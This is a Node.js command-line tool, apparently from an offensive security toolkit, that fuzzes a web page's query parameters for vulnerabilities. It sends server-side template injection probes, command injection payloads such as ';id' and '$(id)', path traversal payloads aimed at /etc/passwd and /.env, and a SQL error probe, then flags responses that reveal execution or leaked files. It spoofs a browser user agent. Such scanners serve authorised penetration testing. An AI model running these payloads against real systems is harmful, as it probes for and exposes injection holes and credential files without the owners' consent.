#!/usr/bin/env node
import { installWebAuth } from "./_web_auth.mjs";
installWebAuth();
// web_param_fuzz.mjs — 参数级漏洞探测：SSTI / 命令注入 / LFI / SQL 报错
// 用法: node tools/attacks/web_param_fuzz.mjs "http://t/s?q=1" [--param q] [--json]
const UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36";
function parseArgs(argv) {
  const o = { url: "", param: "", json: false };
  const a = argv.slice(2);
  for (let i = 0; i < a.length; i += 1) {
    const t = a[i];
    if (t === "--param") o.param = a[++i] || "";
    else if (t === "--json") o.json = true;
    else if (!t.startsWith("--") && !o.url) o.url = t;
  }
  return o;
}
const args = parseArgs(process.argv);
if (!args.url) {
  console.error("用法: node tools/attacks/web_param_fuzz.mjs <url-with-query> [--param q] [--json]");
  process.exit(2);
}
let base;
try { base = new URL(args.url); } catch { console.error("invalid url"); process.exit(2); }
const params = args.param ? [args.param] : [...base.searchParams.keys()];
if (params.length === 0) params.push("q");

const PAYLOADS = [
  { type: "ssti", name: "{{7*7}}", payload: "{{7*7}}", marker: /\b49\b/ },
  { type: "ssti", name: "${7*7}", payload: "${7*7}", marker: /\b49\b/ },
  { type: "ssti", name: "<%= 7*7 %>", payload: "<%= 7*7 %>", marker: /\b49\b/ },
  { type: "cmdi", name: ";id", payload: ";id", marker: /uid=\d+\(/ },
  { type: "cmdi", name: "|id", payload: "|id", marker: /uid=\d+\(/ },
  { type: "cmdi", name: "$(id)", payload: "$(id)", marker: /uid=\d+\(/ },
  { type: "cmdi", name: "`id`", payload: "`id`", marker: /uid=\d+\(/ },
  { type: "lfi", name: "../../../../etc/passwd", payload: "../../../../etc/passwd", marker: /root:x:0:0:/ },
  { type: "lfi", name: "....//....//etc/passwd", payload: "....//....//etc/passwd", marker: /root:x:0:0:/ },
  { type: "lfi", name: ".env", payload: "/.env", marker: /\b(APP_KEY|DB_PASSWORD|SECRET)\b/ },
  { type: "sql-error", name: "'", payload: "'", marker: /you have an error in your sql syntax|sqlstate|quoted string not properly terminated|syntax error at or near|unclosed quotation/i },
];

async function fetchText(url, timeoutMs = 12000) {
  const ctl = new AbortController();
  const timer = setTimeout(() => ctl.abort(), timeoutMs);
  try {
    const res = await fetch(url, { headers: { "user-agent": UA }, redirect: "manual", signal: ctl.signal });
    const text = await res.text();
    return { ok: true, status: res.status, text };
  } catch (e) {
    return { ok: false, status: 0, text: "", error: String((e && e.message) || e) };
  } finally {
    clearTimeout(timer);
  }
}

const baseline = await fetchText(base.toString());
const findings = [];
const details = [];
for (const p of params) {
  for (const pl of PAYLOADS) {
    const u = new URL(base.toString());
    u.searchParams.set(p, pl.payload);
    const r = await fetchText(u.toString());
    const hit = r.ok && pl.marker.test(r.text) && !(baseline.ok && pl.marker.test(baseline.text));
    details.push({ param: p, type: pl.type, payload: pl.name, status: r.status, len: r.text.length, hit });
    if (hit) {
      findings.push({ param: p, type: pl.type, payload: pl.name, status: r.status, evidence: (r.text.match(pl.marker) || [])[0] });
      if (!args.json) console.log(`FUZZ-FOUND [${pl.type}] param=${p} payload=${pl.name} status=${r.status}`);
    }
  }
}
const report = { target: args.url, params, tested: details.length, verdict: findings.length ? "findings" : "no-finding", findings, details };
if (args.json) console.log(JSON.stringify(report, null, 2));
else console.log(`FUZZ-DONE tested=${details.length} findings=${findings.length}`);
process.exit(findings.length ? 0 : 1);
